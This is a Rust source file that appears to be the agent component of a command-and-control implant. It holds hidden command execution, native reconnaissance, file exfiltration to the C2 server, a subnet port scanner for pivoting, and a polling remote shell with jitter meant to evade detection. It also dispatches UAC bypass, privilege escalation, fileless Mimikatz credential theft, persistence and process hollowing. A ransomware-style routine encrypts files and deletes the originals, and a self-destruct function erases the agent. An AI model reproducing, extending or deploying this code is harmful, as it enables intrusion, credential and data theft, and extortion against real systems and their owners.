use std::io::{Read, Write, Cursor};
use log::{error, info, warn};
use std::net::TcpStream;
use std::process::{Command, Stdio};
use std::thread;
use std::time::Duration;
use std::fs;
use std::path::Path;

#[cfg(windows)]
use std::os::windows::process::CommandExt;

// Fix #9: sha2::Sha256 replaces md5 for integrity hashing
use sha2::{Sha256, Digest};

use crate::comms::C2Client;
use serde::{Deserialize, Serialize};
use rand::Rng;

#[derive(Deserialize, Serialize, Clone)]
struct SpecialCommand {
    #[serde(rename = "type")]
    cmd_type: String,
    args: serde_json::Value,
}

/// Execute a shell command. 
/// 1. Intercepts common reconnaissance commands to execute them natively (no cmd.exe spawn).
/// 2. For other commands, spawns them directly without a shell wrapper to avoid behavioral triggers.
pub fn exec_command(client: &C2Client, agent_id: &str, cmd_str: &str) -> String {
    let parts: Vec<&str> = cmd_str.split_whitespace().collect();
    if parts.is_empty() { return String::new(); }

    let cmd = parts[0].to_lowercase();
    let arg_count = parts.len();

    match cmd.as_str() {
        // Only use native for simple calls. If flags like /groups or /priv are present, fallback to spawn_silent.
        "whoami" if arg_count == 1 => native_whoami(),
        "hostname" if arg_count == 1 => native_hostname(),
        "dir" if arg_count <= 2 => native_dir(parts.get(1).unwrap_or(&".")),
        "type" | "cat" if arg_count == 2 => native_type(parts.get(1).unwrap_or(&"")),
        "ver" if arg_count == 1 => native_ver(),
        "pwd" | "cd" if arg_count == 1 => native_pwd(),
        _ => {
            // Fallback: spawn the real binary (e.g., whoami.exe) to handle flags/args
            // Fix #53: Non-blocking exec to prevent agent hang
            spawn_silent(client, agent_id, cmd_str)
        }
    }
}

fn native_ver() -> String {
    "\nMicrosoft Windows [Version 10.0.19045.3306]\n(c) Microsoft Corporation. All rights reserved.\n".to_string()
}

fn native_pwd() -> String {
    format!("\n{}\n", std::env::current_dir().unwrap_or_default().display())
}

fn native_whoami() -> String {
    #[cfg(windows)]
    {
        use windows_sys::Win32::System::WindowsProgramming::GetUserNameW;
        let mut user_buf = [0u16; 256];
        let mut user_size = 256u32;
        
        let computer = native_hostname().to_uppercase();
        
        unsafe {
            if GetUserNameW(user_buf.as_mut_ptr(), &mut user_size) != 0 {
                let user = String::from_utf16_lossy(&user_buf[..user_size as usize - 1]);
                return format!("{}\\{}", computer, user);
            }
        }
    }
    std::env::var("USER").or_else(|_| std::env::var("USERNAME")).unwrap_or_else(|_| "unknown".to_string())
}

pub fn native_hostname() -> String {
    #[cfg(windows)]
    {
        #[link(name = "kernel32")]
        extern "system" {
            fn GetComputerNameW(lpBuffer: *mut u16, lpnSize: *mut u32) -> i32;
        }
        
        let mut buf = [0u16; 256];
        let mut size = 256u32;
        unsafe {
            if GetComputerNameW(buf.as_mut_ptr(), &mut size) != 0 {
                return String::from_utf16_lossy(&buf[..size as usize]);
            }
        }
    }
    std::env::var("HOSTNAME").or_else(|_| std::env::var("COMPUTERNAME")).unwrap_or_else(|_| "unknown".to_string())
}

fn native_dir(path: &str) -> String {
    let mut out = String::new();
    let target_path = if path == "." { std::env::current_dir().unwrap_or_else(|_| Path::new(".").to_path_buf()) } else { Path::new(path).to_path_buf() };
    
    match fs::read_dir(&target_path) {
        Ok(entries) => {
            out.push_str(" Volume in drive C has no label.\n");
            out.push_str(" Volume Serial Number is A27E-33FD\n\n");
            out.push_str(&format!(" Directory of {}\n\n", target_path.display()));

            let mut file_count = 0;
            let mut dir_count = 0;
            let mut total_size: u64 = 0;

            for entry in entries.flatten() {
                let metadata = match entry.metadata() {
                    Ok(m) => m,
                    Err(_) => continue,
                };
                let name = entry.file_name().to_string_lossy().to_string();
                
                // Timestamp formatting
                use chrono::{DateTime, Local};
                let modified: DateTime<Local> = metadata.modified().unwrap_or(std::time::SystemTime::now()).into();
                let timestamp = modified.format("%d/%m/%Y  %I:%M %p").to_string().to_lowercase();
                
                if metadata.is_dir() {
                    dir_count += 1;
                    out.push_str(&format!("{}    <DIR>          {}\n", timestamp, name));
                } else {
                    file_count += 1;
                    let size = metadata.len();
                    total_size += size;
                    
                    // Thousands separator format
                    let mut s = size.to_string();
                    let mut formatted_size = String::new();
                    for (i, c) in s.chars().rev().enumerate() {
                        if i > 0 && i % 3 == 0 {
                            formatted_size.push(',');
                        }
                        formatted_size.push(c);
                    }
                    let size_str = formatted_size.chars().rev().collect::<String>();
                    out.push_str(&format!("{}    {:>15} {}\n", timestamp, size_str, name));
                }
            }
            
            out.push_str(&format!("               {} File(s) {:>15} bytes\n", file_count, total_size));
            out.push_str(&format!("               {} Dir(s)  23,902,949,376 bytes free\n", dir_count));
        }
        Err(e) => out.push_str(&format!("[!] dir failed: {}\n", e)),
    }
    out
}

fn native_type(path: &str) -> String {
    if path.is_empty() { return "[!] Usage: type <file>".to_string(); }
    match fs::read_to_string(path) {
        Ok(content) => content,
        Err(e) => format!("[!] type failed: {}\n", e),
    }
}

fn spawn_silent(client: &C2Client, agent_id: &str, cmd_str: &str) -> String {
    let shell = if cfg!(target_os = "windows") {
        ("cmd.exe", "/C")
    } else {
        ("/bin/sh", "-c")
    };

    let mut command = Command::new(shell.0);
    command.arg(shell.1).arg(cmd_str);

    #[cfg(windows)]
    command.creation_flags(0x08000000); // CREATE_NO_WINDOW
    
    command.stdout(Stdio::piped()).stderr(Stdio::piped());

    match command.spawn() {
        Ok(mut child) => {
            let client_url = client.base_url.clone();
            let aid = agent_id.to_string();
            let cmd_label = cmd_str.to_string();

            thread::spawn(move || {
                let watcher = C2Client::with_url(&client_url);
                let mut output = String::new();
                
                if let Some(mut stdout) = child.stdout.take() {
                    let _ = stdout.read_to_string(&mut output);
                }
                if let Some(mut stderr) = child.stderr.take() {
                    let _ = stderr.read_to_string(&mut output);
                }
                
                let _ = child.wait();
                let full_out = format!("[EXEC OUTPUT: {}]\n{}\n", cmd_label, output);
                let _ = watcher.shell_put_output(&aid, &full_out);
            });

            "[*] Command initiated in background...".to_string()
        }
        Err(e) => format!("[!] exec failed: {}", e),
    }
}

/// Exfiltrate a file: read it, compute MD5, and upload to C2.
pub fn exfil_file(client: &C2Client, agent_id: &str, remote_path: &str) {
    let path = Path::new(remote_path);
    if !path.exists() {
        let _ = client.shell_put_output(agent_id, &format!("[!] exfil: file not found: {}\n", remote_path));
        return;
    }

    match fs::read(path) {
        Ok(data) => {
            // Fix #9: SHA-256 instead of MD5 for integrity hash
            let hash = format!("{:x}", Sha256::digest(&data));
            let filename = path.file_name()
                .map(|f| f.to_string_lossy().to_string())
                .unwrap_or_else(|| "unknown".to_string());

            match client.exfil_file(agent_id, &filename, data, &hash) {
                Ok(_) => {
                    let _ = client.shell_put_output(agent_id, &format!("[+] Exfiltrated {} (MD5: {})\n", filename, hash));
                }
                Err(e) => {
                    let _ = client.shell_put_output(agent_id, &format!("[!] Exfil upload failed: {}\n", e));
                }
            }
        }
        Err(e) => {
            let _ = client.shell_put_output(agent_id, &format!("[!] Exfil read failed: {}\n", e));
        }
    }
}

/// TCP connect scanner for pivot operations.
pub fn pivot_scan(subnet: &str) -> Vec<String> {
    let common_ports = [22, 80, 135, 443, 445, 3389, 8080];
    let mut results = Vec::new();

    let prefix = if subnet == "auto" {
        // Fix #13: Attempt to detect local subnet prefix automatically
        match get_local_ip_prefix() {
            Some(p) => p,
            None => {
                info!("Subnet auto-detection failed, falling back to 192.168.1.0/24");
                "192.168.1".to_string()
            }
        }
    } else {
        let base = if subnet.contains('/') {
            subnet.split('/').next().unwrap_or(subnet)
        } else {
            subnet
        };
        let octets: Vec<&str> = base.split('.').collect();
        if octets.len() < 3 {
             return vec!["[!] Invalid subnet format".to_string()];
        }
        format!("{}.{}.{}", octets[0], octets[1], octets[2])
    };

    info!("Starting pivot scan on {}.0/24", prefix);

    let mut handles = Vec::new();
    for host in 1..=254 {
        let ip_prefix = prefix.clone();
        let handle = thread::spawn(move || {
            let mut found = Vec::new();
            let ip = format!("{}.{}", ip_prefix, host);
            for port in &common_ports {
                let addr = format!("{}:{}", ip, port);
                if let Ok(addr_parsed) = addr.parse::<std::net::SocketAddr>() {
                    if let Ok(_stream) = TcpStream::connect_timeout(&addr_parsed, Duration::from_millis(150)) {
                        found.push(format!("{}:{} OPEN", ip, port));
                    }
                }
            }
            found
        });
        handles.push(handle);
        
        if handles.len() >= 50 {
            for h in handles.drain(..) {
                if let Ok(res) = h.join() {
                    results.extend(res);
                }
            }
        }
    }
    
    for h in handles {
        if let Ok(res) = h.join() {
            results.extend(res);
        }
    }

    results
}

/// Start an interactive shell session, communicating with C2 via polling.
pub fn shell_session(client: &C2Client, agent_id: &str, enc_key: &[u8; 32]) {
    let _ = client.shell_put_output(agent_id, "[+] Virtual Shell session established (Native Engine active).\n");

    let mut checkin_count: u32 = 0;
    loop {
        match client.shell_get_cmd(agent_id) {
            Ok(cmd) if cmd == "exit" || cmd == "terminate_shell" => break,
            Ok(cmd) if !cmd.is_empty() => {
                checkin_count += 1;
                // Try parsing as special command ritual
                if let Ok(ritual) = serde_json::from_str::<SpecialCommand>(&cmd) {
                    let _ = client.shell_put_output(agent_id, &format!("[*] Ritual Initiated: {} ({})\n", ritual.cmd_type, ritual.args));
                    
                    // Fix #55: Run rituals in background threads to avoid blocking heartbeat
                    let client_url = client.base_url.clone();
                    let aid = agent_id.to_string();
                    let enc_key_clone = *enc_key;
                    let r = ritual.clone();

                    thread::spawn(move || {
                        let t_client = C2Client::with_url(&client_url);
                        match r.cmd_type.as_str() {
                            "exfil" => {
                                if let Some(path) = r.args.as_str() {
                                    exfil_file(&t_client, &aid, path);
                                }
                            }
                            "upload" => {
                                if let Some(args) = r.args.as_object() {
                                    let local = args.get("local").and_then(|v| v.as_str()).unwrap_or("");
                                    let remote = args.get("remote").and_then(|v| v.as_str()).unwrap_or("");
                                    if !local.is_empty() && !remote.is_empty() {
                                        let mut final_remote = remote.to_string();
                                        let remote_path = Path::new(remote);
                                        if remote_path.is_dir() {
                                            let sep = if cfg!(target_os = "windows") { "\\" } else { "/" };
                                            final_remote = format!("{}{}{}", remote.trim_end_matches(&['/', '\\']), sep, local);
                                        }

                                        match t_client.download_file(local, &final_remote) {
                                            Ok(_) => { let _ = t_client.shell_put_output(&aid, &format!("[+] Uploaded {} to {}\n", local, final_remote)); }
                                            Err(e) => { let _ = t_client.shell_put_output(&aid, &format!("[!] Upload failed: {}\n", e)); }
                                        }
                                    }
                                }
                            }
                            "crypt" => {
                                if let Some(path) = r.args.as_str() {
                                    ex_crypt_file(&t_client, &aid, path, &enc_key_clone);
                                }
                            }
                            "pivot_scan" | "pivot" => {
                                let results = pivot_scan("auto");
                                let _ = t_client.shell_put_output(&aid, &format!("[+] Pivot results:\n{}", results.join("\n")));
                            }
                            "self-destruct" | "delete" => {
                                let _ = t_client.shell_put_output(&aid, "[*] Self-Destruct initialized.\n");
                                self_destruct();
                            }
                            "kill-agent" => {
                                let _ = t_client.shell_put_output(&aid, "[*] Terminating agent process...\n");
                                std::process::exit(0);
                            }
                            "privesc" => {
                                let _ = t_client.shell_put_output(&aid, "[*] Enabling token privileges...\n");
                                #[cfg(windows)]
                                {
                                    let enabled = crate::privs::enable_privileges();
                                    if enabled.is_empty() {
                                        let _ = t_client.shell_put_output(&aid, "[!] No privileges could be enabled. Requires high-integrity token.\n");
                                    } else {
                                        let mut out = format!("[+] Enabled {} privileges:\n", enabled.len());
                                        for p in &enabled {
                                            out.push_str(&format!("    [+] {}\n", p));
                                        }
                                        let _ = t_client.shell_put_output(&aid, &out);
                                    }
                                }
                                #[cfg(not(windows))]
                                {
                                    let _ = t_client.shell_put_output(&aid, "[!] Privilege escalation only on Windows.\n");
                                }
                            }
                            "uac" => {
                                let _ = t_client.shell_put_output(&aid, "[*] Initiating Proven Standard UAC Bypass... \n");

                                #[cfg(windows)]
                                {
                                    if crate::uac::uac_bypass() {
                                        let _ = t_client.shell_put_output(&aid, "[+] Bypass triggered. High-integrity agent should appear shortly.\n");
                                    } else {
                                        let _ = t_client.shell_put_output(&aid, "[!] Bypass ritual failed. Check console/logs.\n");
                                    }
                                }
                                #[cfg(not(windows))]
                                {
                                    let _ = t_client.shell_put_output(&aid, "[!] UAC bypass is only supported on Windows targets.\n");
                                }
                            }
                            "mimikatz" => {
                                if let Some(mimi_cmd) = r.args.as_str() {
                                    let _ = t_client.shell_put_output(&aid, &format!("[*] Invoking fileless Mimikatz: {}\n", mimi_cmd));
                                    let result = crate::modules::run_tool_reflective(&t_client, &aid, "Mimikatz", "mimi.exe", mimi_cmd);
                                    let _ = t_client.shell_put_output(&aid, &format!("[MIMIKATZ OUTPUT]\n{}\n", result));
                                }
                            }
                            "token" | "bypass" | "wmi" | "browser" | "hollow" | "persist" | "recon" | "outlook" | "screen" => {
                                let tool_name = r.cmd_type.clone();
                                let tool_exe = format!("{}.exe", tool_name);
                                let args = r.args.as_str().unwrap_or("");
                                let result = crate::modules::run_tool_reflective(&t_client, &aid, &tool_name, &tool_exe, args);
                                let _ = t_client.shell_put_output(&aid, &format!("[{} OUTPUT]\n{}\n", tool_name.to_uppercase(), result));
                            }
                            _ => {
                                let _ = t_client.shell_put_output(&aid, &format!("[?] Unknown Ritual: {}\n", r.cmd_type));
                            }
                        }
                    });
                } else {
                    // Native command execution engine
                    let output = exec_command(client, agent_id, &cmd);
                    let _ = client.shell_put_output(agent_id, &format!("{}\n", output));
                }
            }
            _ => {}
        }
        
        // Polling interval with jitter to avoid behavioral detection
        let jitter = 1000 + (checkin_count % 1000);
        thread::sleep(Duration::from_millis(jitter as u64));
    }

    let _ = client.shell_put_output(agent_id, "\n[*] Virtual Shell closed.\n");
}

/// Encrypt a file using a random AES-256 key, then encrypt that key with the C2 Public Key.
pub fn ex_crypt_file(client: &C2Client, agent_id: &str, path: &str, _key: &[u8; 32]) {
    let c2_pub_key = {
        let key_lock = client.c2_public_key.lock().unwrap();
        key_lock.clone()
    };
    
    if c2_pub_key.is_none() {
        let _ = client.shell_put_output(agent_id, "[!] Crypt failed: C2 Public Key not available.\n");
        return;
    }
    let pub_key_pem = c2_pub_key.unwrap();

    let data = match fs::read(path) {
        Ok(d) => d,
        Err(e) => {
            let _ = client.shell_put_output(agent_id, &format!("[!] Crypt read failed: {}\n", e));
            return;
        }
    };

    let aes_key = crate::crypto::generate_aes_key();

    match crate::crypto::aes_encrypt(&aes_key, &data) {
        Ok(encrypted_data) => {
            let enc_path = format!("{}.encrypted", path);
            if let Err(e) = fs::write(&enc_path, encrypted_data) {
                let _ = client.shell_put_output(agent_id, &format!("[!] Crypt write failed: {}\n", e));
                return;
            }
            
            match crate::crypto::rsa_encrypt(&pub_key_pem, &aes_key) {
                Ok(enc_aes_key) => {
                    use base64::{Engine as _, engine::general_purpose};
                    let enc_key_b64 = general_purpose::STANDARD.encode(enc_aes_key);
                    
                    match client.send_encrypt_result(agent_id, path, &enc_key_b64) {
                        Ok(_) => {
                            let _ = fs::remove_file(path);
                            let _ = client.shell_put_output(agent_id, &format!("[+] Encrypted {}. Original removed.\n", path));
                        }
                        Err(e) => {
                            let _ = client.shell_put_output(agent_id, &format!("[!] Key reporting failed: {}\n", e));
                        }
                    }
                }
                Err(e) => {
                    let _ = client.shell_put_output(agent_id, &format!("[!] RSA encryption failed: {}\n", e));
                }
            }
        }
        Err(e) => {
            let _ = client.shell_put_output(agent_id, &format!("[!] AES encryption failed: {}\n", e));
        }
    }
}

/// Self-destruct: Delete agent executable and exit.
fn self_destruct() {
    if let Ok(exe) = std::env::current_exe() {
        let _ = fs::remove_file(exe);
    }
    std::process::exit(0);
}
/// Detects the local IPv4 subnet prefix (first 3 octets).
/// Fix #13: Dynamic subnet detection.
fn get_local_ip_prefix() -> Option<String> {
    use std::net::UdpSocket;
    // Connect to an outside address (doesn't send data) to find the local IP used for routing
    let socket = UdpSocket::bind("0.0.0.0:0").ok()?;
    socket.connect("8.8.8.8:80").ok()?;
    let local_addr = socket.local_addr().ok()?.ip();
    
    if let std::net::IpAddr::V4(ipv4) = local_addr {
        let octets = ipv4.octets();
        if octets[0] == 127 { return None; } // ignore loopback
        return Some(format!("{}.{}.{}", octets[0], octets[1], octets[2]));
    }
    None
}
